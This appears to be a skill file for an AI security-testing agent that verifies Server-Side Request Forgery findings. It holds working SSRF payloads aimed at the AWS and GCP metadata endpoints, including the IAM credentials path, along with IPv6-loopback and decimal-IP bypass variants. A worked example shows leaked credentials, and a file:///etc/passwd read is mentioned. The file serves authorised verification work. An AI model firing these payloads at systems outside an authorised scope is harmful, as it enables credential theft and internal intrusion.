---
name: ssrf
version: 1.0.0
description: Verify Server-Side Request Forgery (SSRF) by re-testing URL/fetch params with internal metadata payloads and a public control http_request probe
triggers:
  type:
    - server_side_request_forgery
  owasp:
    - "API7:2023 - Server Side Request Forgery"
  url_pattern: "(?i)(url|uri|endpoint|webhook|fetch|target|dest|destination|host|site|link|src|redirect)=\\S+://"
---

# SSRF

## Applies when
- `candidate.type` is `server_side_request_forgery`
- `candidate.owasp_category` is `API7:2023 - Server Side Request Forgery`
- The candidate URL carries a URL/fetch parameter (`url`, `uri`, `endpoint`, `webhook`, `fetch`, `target`, `dest`, `destination`, `host`, `site`, `link`, `src`, `redirect`) that the server fetches server-side

## Required evidence
- **OOB callback** (DNS / HTTP hit on a collaborator URL) — strongest signal.
- **Definitive internal-only response** (e.g. AWS IMDS `ami-id` / `instance-id`, GCP metadata server signature, internal-only service reachable from the target but not from the public internet). A 200 with a diverted URL alone is WEAK (per SYSTEM_PROMPT rule 3, SSRF branch) — the body must contain content that proves internal access, not just a successful redirect.
- Body markers: `ami-id`, `instance-id`, `meta-data`, `computeMetadata/v1`, `AccessKeyId`, internal service banners.
- Avoid mass internal scanning — one or two metadata endpoints is enough; stay in scope.

## Probe recipe (≤ 2 rounds)

### Round 1 — internal / metadata payload
Send the candidate write request with a link-local / metadata URL as the fetch target. Use the link-local IPv4 (169.254.169.254) or a known internal-loopback alias. If the target uses IMDSv1, plain `169.254.169.254` is enough; if IMDSv2 is enforced you need the token header too.

```python
http_request(
    method="POST",
    url=candidate.url,
    headers={"Content-Type": "application/json"},
    body='{"webhook":"http://169.254.169.254/latest/meta-data/"}',
    authenticated=True,
    token_name="default",
)
```

Variants for cloud and IPv6 bypasses:

```python
# GCP metadata (requires Metadata-Flavor: Google header — set via the request body if the API forwards headers)
http_request(
    method="POST",
    url=candidate.url,
    body='{"url":"http://metadata.google.internal/computeMetadata/v1/"}',
    authenticated=True,
    token_name="default",
)

# IPv6 loopback
http_request(method="POST", url=candidate.url, body='{"url":"http://[::1]/"}')

# Decimal IP encoding of 169.254.169.254 → http://2852039166/
http_request(method="POST", url=candidate.url, body='{"url":"http://2852039166/latest/meta-data/"}')
```

What to look for in the response body or any callback: `ami-id`, `instance-id`, `meta-data`, GCP compute metadata fields, internal service signatures — NOT just a generic 200.

### Round 2 — negative control (public URL)
Send the same write with a public, attacker-controlled (or well-known) URL. The endpoint should also succeed — that is the control. The DIFFERENCE between R1 and R2 is the signal: R1 returns internal-only content OR fires an OAST callback, while R2 returns a normal public response.

```python
http_request(
    method="POST",
    url=candidate.url,
    headers={"Content-Type": "application/json"},
    body='{"webhook":"http://example.com/"}',
    authenticated=True,
    token_name="default",
)
```

A working negative control returns a generic 200 (or a benign response). If R1 also returns a generic 200 indistinguishable from R2, the finding is weak — downgrade to `inconclusive` and let the primary analyst escalate to OAST.

## Worked example

```python
# Round 1 — IMDS via link-local
http_request(
    method="POST",
    url="https://api.target/api/webhook/register",
    body='{"webhook":"http://169.254.169.254/latest/meta-data/iam/security-credentials/"}',
    authenticated=True,
    token_name="default",
)
# Observation: status=200, body contains {"AccessKeyId":"ASIA...","SecretAccessKey":"...","Token":"..."}.
# This is definitive internal-only content — the public internet cannot reach 169.254.169.254.

add_note(key="r1_marker", value="AWS credential object leaked via IMDS")

# Round 2 — public control
http_request(
    method="POST",
    url="https://api.target/api/webhook/register",
    body='{"webhook":"http://example.com/"}',
    authenticated=True,
    token_name="default",
)
# Observation: status=200, generic response — webhook was registered, no internal content.
```

## Decision shortcut
- **R1 returns internal-only content (metadata, internal service signature, OAST callback fires)** → `submit_verdict(verdict="confirmed", rationale="server fetched internal-only resource via SSRF; content proves internal access", evidence=<R1 body excerpt, redact secrets>)`
- **R1 returns a generic 200 indistinguishable from R2** → `submit_verdict(verdict="inconclusive", rationale="URL fetched but no internal-only marker; weak SSRF signal, needs OAST", evidence=<R1 and R2 bodies>)`
- **R1 returns 400 / 403 / blocked by URL allowlist** → `submit_verdict(verdict="rejected", rationale="server rejected the internal URL; SSRF mitigated", evidence=<R1 status>)`
- **R1 returns the same public content as R2 with no differential** → `submit_verdict(verdict="inconclusive", rationale="could not demonstrate SSRF — no differential between internal and public URL fetches", evidence=<both bodies>)`

## Out of scope
- File scheme reads (`file:///etc/passwd`) — see `path-traversal` skill (file-content markers are the evidence; the server fetched a file, not a URL).
- Blind SSRF where the callback URL infrastructure is not available — OAST is out of scope of this skill (no `oast_callback_url` tool currently bound). Verifier should mark `inconclusive` and recommend OAST escalation.
- Open redirect that lands on internal services — different finding type (`security_misconfiguration`); the redirect itself is the bug, not the server-side fetch.
